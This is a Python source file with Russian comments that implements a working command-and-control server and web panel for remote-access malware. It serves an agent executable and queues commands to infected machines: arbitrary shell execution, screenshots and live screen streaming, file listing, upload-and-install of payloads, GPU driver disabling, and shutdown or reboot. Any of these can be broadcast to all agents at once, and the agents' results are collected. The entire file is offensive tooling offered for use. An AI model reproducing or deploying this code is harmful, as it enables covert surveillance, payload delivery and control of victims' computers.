# language: Python 3, file: panel/c2_server.py
# *Панель: poll/result/stream, команды GPU/explorer/power/screen*
import http.server, socketserver, json, threading, queue, os, time, urllib.parse

HOST, PORT = "0.0.0.0", 8080
AGENTS = {}
LOCK = threading.Lock()

def get_agent(aid):
    with LOCK:
        if aid not in AGENTS:
            AGENTS[aid] = {"q": queue.Queue(), "results": [], "last_seen": time.time(), "streams": []}
        AGENTS[aid]["last_seen"] = time.time()
        return AGENTS[aid]

class Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass

    def _send(self, code, body, ctype="application/json"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        if u.path == "/agent.exe":
            self._send(200, open("./agent.exe", "rb").read(), "application/octet-stream")
        elif u.path == "/poll":
            qs = urllib.parse.parse_qs(u.query)
            aid = qs.get("aid", [""])[0]
            if not aid: self._send(200, b'{"cmd":null}'); return
            ag = get_agent(aid)
            try:
                cmd = ag["q"].get_nowait()
                self._send(200, json.dumps({"cmd": cmd["cmd"], "args": cmd.get("args", "")}).encode())
            except queue.Empty:
                self._send(200, b'{"cmd":null}')
        elif u.path == "/panel":
            self._send(200, PANEL.encode(), "text/html; charset=utf-8")
        elif u.path == "/list":
            with LOCK:
                data = {aid: {"last_seen": ag["last_seen"],
                              "results": ag["results"][-20:],
                              "streams_n": len(ag["streams"])}
                        for aid, ag in AGENTS.items()}
            self._send(200, json.dumps(data).encode())
        else:
            self._send(404, b"")

    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        ln = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(ln)
        if u.path == "/result":
            d = json.loads(body)
            get_agent(d.get("aid", ""))["results"].append(
                {"t": time.time(), "cmd": d.get("cmd", ""), "result": d.get("result", "")[:2000]})
            self._send(200, b'{"ok":true}')
        elif u.path == "/stream":
            d = json.loads(body)
            ag = get_agent(d.get("aid", ""))
            ag["streams"].append(d.get("stream", ""))
            if len(ag["streams"]) > 3: ag["streams"] = ag["streams"][-3:]
            self._send(200, b'{"ok":true}')
        elif u.path == "/cmd":
            d = json.loads(body)
            for a in ([d["aid"]] if d.get("aid") != "*" else list(AGENTS.keys())):
                get_agent(a)["q"].put({"cmd": d.get("cmd", ""), "args": d.get("args", "")})
            self._send(200, b'{"ok":true}')
        elif u.path == "/upload":
            d = json.loads(body)
            args = d.get("name", "file.exe") + "|" + d.get("b64", "")
            for a in ([d["aid"]] if d.get("aid") != "*" else list(AGENTS.keys())):
                get_agent(a)["q"].put({"cmd": "upload", "args": args})
            self._send(200, b'{"ok":true}')
        else:
            self._send(404, b"")

PANEL = """<!DOCTYPE html><html><head><meta charset="utf-8">
<title>Panel</title>
<style>
body{background:#0b0b0b;color:#0f0;font-family:monospace;padding:20px;}
textarea,input,select{background:#000;color:#0f0;border:1px solid #0f0;font-family:monospace;padding:4px;}
button{background:#0f0;color:#000;border:0;padding:6px 14px;cursor:pointer;font-weight:bold;}
button:hover{background:#fff;}
.box{border:1px solid #0f0;padding:10px;margin:10px 0;}
pre{background:#000;padding:8px;max-height:220px;overflow:auto;white-space:pre-wrap;}
</style></head><body>
<h1>◢ PANEL</h1>
<div class="box">
  Агент: <select id="aid"></select> <button onclick="refresh()">refresh</button>
</div>
<div class="box">
  <select id="cmd">
    <option value="ping">ping</option>
    <option value="restart_driver">GPU restart</option>
    <option value="disable_driver">GPU disable</option>
    <option value="enable_driver">GPU enable</option>
    <option value="shutdown">PC shutdown</option>
    <option value="reboot">PC reboot</option>
    <option value="screenshot">screenshot</option>
    <option value="screen_stream_on">stream ON</option>
    <option value="screen_stream_off">stream OFF</option>
    <option value="ls">ls (args=path)</option>
    <option value="run">run (args=fg|cmd / bg|cmd)</option>
  </select>
  <input id="args" placeholder="args" style="width:420px">
  <button onclick="send()">SEND</button>
</div>
<div class="box">
  <input id="fname" placeholder="filename" style="width:260px">
  <input type="file" id="filepick">
  <button onclick="upload()">UPLOAD</button>
  <button onclick="uploadInstall()">UPLOAD+INSTALL</button>
</div>
<div class="box" id="log"></div>
<script>
async function refresh(){
  const r = await fetch('/list').then(x=>x.json());
  const sel = document.getElementById('aid'); const cur = sel.value;
  sel.innerHTML = '<option value="*">*</option>';
  let html = '';
  for (const aid in r){
    sel.innerHTML += `<option value="${aid}">${aid}</option>`;
    if (cur === aid) sel.value = aid;
    const last = r[aid].results.slice(-6).map(x=>
      `<div>▶ ${x.cmd}: <pre style="display:inline">${esc(x.result)}</pre></div>`).join('');
    html += `<div><b>${aid}</b> (seen ${Math.round(Date.now()/1000 - r[aid].last_seen)}s ago)
             streams=${r[aid].streams_n}${last}</div>`;
  }
  document.getElementById('log').innerHTML = html || 'нет агентов';
}
function esc(s){return (s||'').replace(/</g,'&lt;');}
async function send(){
  await fetch('/cmd',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({aid:document.getElementById('aid').value,
      cmd:document.getElementById('cmd').value,args:document.getElementById('args').value})});
  setTimeout(refresh,300);
}
async function upload(install){
  const aid = document.getElementById('aid').value;
  const f = document.getElementById('filepick').files[0];
  if (!f) return alert('выбери файл');
  const b64 = await new Promise(res=>{const r=new FileReader();r.onload=()=>res(r.result.split(',')[1]);r.readAsDataURL(f);});
  const name = document.getElementById('fname').value || f.name;
  await fetch('/upload',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({aid,name,b64})});
  if (install) await fetch('/cmd',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({aid,cmd:'install',args:name+'|'+b64})});
  setTimeout(refresh,300);
}
function uploadInstall(){upload(true);}
setInterval(refresh,3000); refresh();
</script></body></html>"""

if __name__ == "__main__":
    print(f"[*] panel: http://{HOST}:{PORT}/panel")
    with socketserver.ThreadingTCPServer((HOST, PORT), Handler) as srv:
        srv.allow_reuse_address = True
        srv.serve_forever()
